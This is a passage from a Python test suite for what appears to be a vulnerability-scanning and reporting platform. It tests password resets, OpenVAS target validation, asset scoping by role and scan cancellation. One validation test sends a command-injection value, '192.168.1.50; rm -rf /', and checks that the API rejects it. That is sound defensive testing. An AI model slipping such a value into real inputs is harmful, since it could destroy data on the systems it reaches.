        "/api/v1/auth/reset-password",
        json={"token": raw_token, "new_password": "AnotherPassword2026!"},
    )
    assert reuse_resp.status_code == 400

    # 5. Admin-triggered password reset dispatches email & logs ADMIN_TRIGGERED_PASSWORD_RESET
    disable_celery_email_dispatch.clear()
    admin_reset = client.post(
        f"/api/v1/users/{target_user['id']}/send-password-reset",
        headers=admin_headers,
    )
    assert admin_reset.status_code == 200
    assert len(disable_celery_email_dispatch) == 1
    assert disable_celery_email_dispatch[0]["recipient"] == "reset-target@avmrps.local"

    # 6. Admin direct temp password works too
    temp_resp = client.post(
        f"/api/v1/users/{target_user['id']}/set-temp-password",
        headers=admin_headers,
        json={"temporary_password": "TempAdminSet2026!"},
    )
    assert temp_resp.status_code == 200
    assert (
        client.post(
            "/api/v1/auth/login",
            json={"email": "reset-target@avmrps.local", "password": "TempAdminSet2026!"},
        ).status_code
        == 200
    )

    actions = {log.action for log in db_session.scalars(sa_select(AuditLog)).all()}
    assert {
        "PASSWORD_RESET_COMPLETED",
        "ADMIN_TRIGGERED_PASSWORD_RESET",
        "ADMIN_SET_TEMP_PASSWORD",
    } <= actions


def test_openvas_health_validation_and_mocked_gmp_scan(
    client, db_session, monkeypatch: pytest.MonkeyPatch
):
    from app.core.config import get_settings
    from app.scanners import openvas_scanner
    from app.tasks.ingestion_tasks import execute_openvas_scan

    _, secops_headers = create_test_user(
        db_session, "secops-openvas@avmrps.local", UserRole.SECOPS, "SecOps OpenVAS"
    )

    # 1. Health & capabilities report graceful offline status when disabled
    monkeypatch.setenv("OPENVAS_ENABLED", "false")
    get_settings.cache_clear()

    health_resp = client.get("/api/v1/scans/openvas/health", headers=secops_headers)
    assert health_resp.status_code == 200
    hdata = health_resp.json()
    assert hdata["enabled"] is False
    assert hdata["reachable"] is False
    assert "docker-compose.openvas.yml" in hdata["message"]

    caps_resp = client.get("/api/v1/scans/capabilities", headers=secops_headers)
    assert caps_resp.status_code == 200
    cdata = caps_resp.json()
    assert cdata["openvas_enabled"] is False
    assert cdata["openvas_reachable"] is False

    # 2. Target validation rejects shell injection and public IPs for OPENVAS, and normalizes URL/port
    for bad_target in (
        "192.168.1.50; rm -rf /",
        "8.8.8.8",
        "example.com",
        "https://example.com",
        "10.0.0.0/16",
    ):
        bad_resp = client.post(
            "/api/v1/scans/run",
            headers=secops_headers,
            json={"scanner_type": "OPENVAS", "target": bad_target},
        )
        assert bad_resp.status_code == 422

    from app.services.active_scanner import validate_active_scan_target

    assert validate_active_scan_target(ScannerType.OPENVAS, "http://lab-sqli-web:5000") == "lab-sqli-web"
    assert validate_active_scan_target(ScannerType.OPENVAS, "192.168.1.50:8080") == "192.168.1.50"

    # 3. Mocked GMP execution ingests OpenVAS XML and normalizes findings cleanly
    xml_fixture = (FIXTURES_DIR / "openvas_initial.xml").read_bytes()
    captured_calls: list[dict] = []

    def fake_gmp_scan(target: str, scan_profile: str = "Full and fast", on_progress=None, **_kw):
        captured_calls.append({"target": target, "scan_profile": scan_profile})
        if on_progress:
            on_progress(50, "Running")
            on_progress(100, "Done")
        return xml_fixture

    monkeypatch.setattr(openvas_scanner, "run_openvas_gmp_scan", fake_gmp_scan)
    offline_client = _build_offline_threat_client()
    monkeypatch.setattr(
        scans_api,
        "dispatch_openvas_scan",
        lambda job_id, target, scan_profile="Full and fast", target_hostname=None: execute_openvas_scan(
            db_session,
            UUID(job_id),
            target=target,
            scan_profile=scan_profile,
            target_hostname=target_hostname,
            threat_client=offline_client,
        ),
    )

    run_resp = client.post(
        "/api/v1/scans/run",
        headers=secops_headers,
        json={
            "scanner_type": "OPENVAS",
            "target": "192.168.1.50/32",
            "scan_profile": "Full and fast",
            "target_hostname": "vm-edge-01",
        },
    )
    assert run_resp.status_code == 202
    job_id = run_resp.json()["id"]
    assert captured_calls == [{"target": "192.168.1.50/32", "scan_profile": "Full and fast"}]

    job_resp = client.get(f"/api/v1/scans/{job_id}", headers=secops_headers)
    assert job_resp.status_code == 200
    assert job_resp.json()["status"] == ScanJobStatus.COMPLETED.value
    assert job_resp.json()["total_findings"] == 2
    assert job_resp.json()["scanner_type"] == ScannerType.OPENVAS.value

    findings_resp = client.get(
        f"/api/v1/findings?scan_job_id={job_id}", headers=secops_headers
    )
    assert findings_resp.status_code == 200
    items = findings_resp.json()["items"]
    assert len(items) == 2
    assert {f["vulnerability"]["cve_id"] for f in items} == {"CVE-2021-44228", "CVE-2022-22965"}
    assert all(f["asset"]["hostname"] == "vm-edge-01" for f in items)
    assert all(f["scanner_type"] == ScannerType.OPENVAS.value for f in items)
    get_settings.cache_clear()


def test_detected_technologies_persist_on_assets_scan_jobs_and_pdf_section_02(
    client, db_session, monkeypatch: pytest.MonkeyPatch
):
    from app.services.report_generator import build_report_data, generate_pdf_report

    _, secops_headers = create_test_user(
        db_session, "secops-tech@avmrps.local", UserRole.SECOPS, "SecOps Tech"
    )
    offline_client = _build_offline_threat_client()
    monkeypatch.setattr(
        scans_api,
        "dispatch_scan_ingestion",
        lambda job_id: process_scan_job(db_session, UUID(job_id), offline_client),
    )

    nuclei_bytes = "\n".join(
        [
            '{"template-id":"tech-detect","info":{"name":"Tech Detect","severity":"info","tags":["tech"]},"matcher-name":"laravel","extracted-results":["10.1"],"matched-at":"http://lab-laravel.local"}',
            '{"template-id":"tech-detect","info":{"name":"Tech Detect","severity":"info","tags":["tech"]},"matcher-name":"php","extracted-results":["8.2"],"matched-at":"http://lab-laravel.local"}',
            '{"template-id":"CVE-2024-9999","info":{"name":"Sample Web Flaw","severity":"high","classification":{"cve-id":["CVE-2024-9999"],"cwe-id":["CWE-79"],"cvss-score":7.5}},"matched-at":"http://lab-laravel.local/search"}',
        ]
    ).encode("utf-8")

    up_resp = client.post(
        "/api/v1/scans/upload",
        headers=secops_headers,
        data={"scanner_type": ScannerType.NUCLEI.value},
        files={"file": ("nuclei_tech.jsonl", nuclei_bytes, "application/json")},
    )
    assert up_resp.status_code == 202
    job_id = up_resp.json()["id"]

    job_resp = client.get(f"/api/v1/scans/{job_id}", headers=secops_headers)
    assert job_resp.status_code == 200
    job_techs = {t["name"]: t for t in job_resp.json()["detected_technologies"]}
    assert job_techs["Laravel"]["version"] == "10.1"
    assert job_techs["PHP"]["version"] == "8.2"

    assets_resp = client.get("/api/v1/assets?search=lab-laravel.local", headers=secops_headers)
    assert assets_resp.status_code == 200
    asset_items = assets_resp.json()
    assert len(asset_items) == 1
    asset_techs = {t["name"]: t for t in asset_items[0]["detected_technologies"]}
    assert asset_techs["Laravel"]["version"] == "10.1"
    assert asset_techs["PHP"]["version"] == "8.2"

    report = build_report_data(db_session, scan_job_id=UUID(job_id))
    report_tech_names = {(t.name, t.version) for t in report.detected_technologies}
    assert ("Laravel", "10.1") in report_tech_names
    assert ("PHP", "8.2") in report_tech_names

    pdf_bytes = generate_pdf_report(report)
    assert pdf_bytes.startswith(b"%PDF")
    assert len(pdf_bytes) > 2500

    export_resp = client.get(
        f"/api/v1/reports/export?format=pdf&scan_job_id={job_id}",
        headers=secops_headers,
    )
    assert export_resp.status_code == 200
    assert export_resp.content.startswith(b"%PDF")


def test_asset_detail_endpoint_and_developer_scoping(
    client, db_session, monkeypatch: pytest.MonkeyPatch
):
    _, secops_headers = create_test_user(
        db_session, "secops-asset-detail@avmrps.local", UserRole.SECOPS, "SecOps Detail"
    )
    dev_user, dev_headers = create_test_user(
        db_session, "dev-asset-detail@avmrps.local", UserRole.DEVELOPER, "Scoped Dev"
    )
    offline_client = _build_offline_threat_client()
    monkeypatch.setattr(
        scans_api,
        "dispatch_scan_ingestion",
        lambda job_id: process_scan_job(db_session, UUID(job_id), offline_client),
    )

    trivy_bytes = (FIXTURES_DIR / "trivy_initial.json").read_bytes()
    up_resp = client.post(
        "/api/v1/scans/upload",
        headers=secops_headers,
        data={"scanner_type": ScannerType.TRIVY.value},
        files={"file": ("trivy_initial.json", trivy_bytes, "application/json")},
    )
    assert up_resp.status_code == 202

    assets = client.get("/api/v1/assets", headers=secops_headers).json()
    target_asset = next(a for a in assets if a["hostname"] == "ghcr.io/acme/checkout-api:1.4.0")

    detail_resp = client.get(f"/api/v1/assets/{target_asset['id']}", headers=secops_headers)
    assert detail_resp.status_code == 200
    detail = detail_resp.json()
    assert detail["hostname"] == "ghcr.io/acme/checkout-api:1.4.0"
    assert detail["asset_type"] == "Container"
    assert detail["exposure"] == "Internal"
    assert detail["os"] == "alpine 3.19.1"
    assert detail["tier"] == 3
    assert detail["last_scanned_at"] is not None
    assert any(t["name"] == "Alpine Linux" for t in detail["detected_technologies"])
    assert detail["findings_summary"]["total"] == 3
    assert detail["findings_summary"]["open_count"] == 3
    assert len(detail["recent_scans"]) >= 1
    assert detail["recent_scans"][0]["scanner_type"] == "TRIVY"

    # Unscoped Developer gets 403 Forbidden
    denied = client.get(f"/api/v1/assets/{target_asset['id']}", headers=dev_headers)
    assert denied.status_code == 403

    # Once assigned 1 finding on that asset, Developer sees only their 1 scoped finding in summary
    asset_findings = client.get(
        f"/api/v1/findings?asset_id={target_asset['id']}", headers=secops_headers
    ).json()["items"]
    client.patch(
        f"/api/v1/findings/{asset_findings[0]['id']}",
        headers=secops_headers,
        json={"assigned_user_id": str(dev_user.id)},
    )
    dev_detail = client.get(f"/api/v1/assets/{target_asset['id']}", headers=dev_headers)
    assert dev_detail.status_code == 200
    assert dev_detail.json()["findings_summary"]["total"] == 1


def test_scan_cancellation_rbac_audit_openvas_and_process_termination(
    client, db_session, monkeypatch: pytest.MonkeyPatch
):
    import sys
    import threading
    import time
    from sqlalchemy import select as sa_select
    from app.core.cancellation import clear_scan_cancelled, is_scan_cancelled, mark_scan_cancelled
    from app.db.models import ScanJob
    from app.tasks import ingestion_tasks

    _, secops_headers = create_test_user(
        db_session, "secops-cancel@avmrps.local", UserRole.SECOPS, "SecOps Cancel"
    )
    _, dev_headers = create_test_user(
        db_session, "dev-cancel@avmrps.local", UserRole.DEVELOPER, "Dev Blocked"
    )

    revoked_ids: list[str] = []
    stopped_openvas_ids: list[str] = []
    monkeypatch.setattr(scans_api, "revoke_celery_task", lambda tid: revoked_ids.append(tid))
    monkeypatch.setattr(
        scans_api, "stop_openvas_task", lambda eid: (stopped_openvas_ids.append(eid) or True)
    )
    monkeypatch.setattr(
        scans_api,
        "dispatch_openvas_scan",
        lambda job_id, target, scan_profile="Full and fast", target_hostname=None: "celery-task-openvas-99",
    )

    # 1. Queue an OpenVAS scan and attach an external GMP task ID
    run_resp = client.post(
        "/api/v1/scans/run",
        headers=secops_headers,
        json={"scanner_type": "OPENVAS", "target": "192.168.1.50"},
    )
    assert run_resp.status_code == 202
    job_id = run_resp.json()["id"]
    assert run_resp.json()["celery_task_id"] == "celery-task-openvas-99"

    job_row = db_session.scalar(sa_select(ScanJob).where(ScanJob.id == UUID(job_id)))
    job_row.status = ScanJobStatus.RUNNING.value
    job_row.external_task_id = "gvm-task-uuid-1234"
    db_session.commit()

    # 2. Developer is blocked (403 Forbidden)
    dev_cancel = client.post(f"/api/v1/scans/{job_id}/cancel", headers=dev_headers)
    assert dev_cancel.status_code == 403

    # 3. SecOps cancels -> CANCELLED, Redis flag set, Celery revoked, OpenVAS stop_task called, audited
    cancel_resp = client.post(f"/api/v1/scans/{job_id}/cancel", headers=secops_headers)
    assert cancel_resp.status_code == 200
    assert cancel_resp.json()["status"] == ScanJobStatus.CANCELLED.value
    assert is_scan_cancelled(job_id) is True
    assert revoked_ids == ["celery-task-openvas-99"]
    assert stopped_openvas_ids == ["gvm-task-uuid-1234"]

    # 4. Cancelling an already CANCELLED job returns 409 Conflict
    again_resp = client.post(f"/api/v1/scans/{job_id}/cancel", headers=secops_headers)
    assert again_resp.status_code == 409

    cancel_audits = db_session.scalars(
        sa_select(AuditLog).where(AuditLog.action == "SCAN_CANCELLED")
    ).all()
    assert len(cancel_audits) >= 1
    assert cancel_audits[-1].state_after["external_task_id"] == "gvm-task-uuid-1234"
    clear_scan_cancelled(job_id)

    # 5. Real Popen process-group termination test: sleep process exits promptly on cancel flag
    monkeypatch.setattr(
        scans_api,
        "dispatch_active_scan",
        lambda job_id, scanner_type, target, target_hostname=None: "celery-task-proc-1",
    )
    proc_job_resp = client.post(
        "/api/v1/scans/run",
        headers=secops_headers,
        json={"scanner_type": "NMAP_VULNERS", "target": "127.0.0.1"},
    )
    assert proc_job_resp.status_code == 202
    proc_job_id = UUID(proc_job_resp.json()["id"])

    monkeypatch.setattr(
        ingestion_tasks,
        "build_active_scan_command",
        lambda *_a, **_kw: [sys.executable, "-c", "import time; time.sleep(30)"],
    )

    def _trigger_cancel():
        time.sleep(0.5)
        mark_scan_cancelled(proc_job_id)

    t = threading.Thread(target=_trigger_cancel, daemon=True)
    t.start()
    started_at = time.monotonic()
    result_job = ingestion_tasks.execute_active_scan(
        db_session, proc_job_id, ScannerType.NMAP_VULNERS.value, "127.0.0.1"
    )
    elapsed = time.monotonic() - started_at
    t.join(timeout=2)

    assert result_job.status == ScanJobStatus.CANCELLED.value
    assert result_job.total_findings == 0
    assert elapsed < 6.0
    clear_scan_cancelled(proc_job_id)
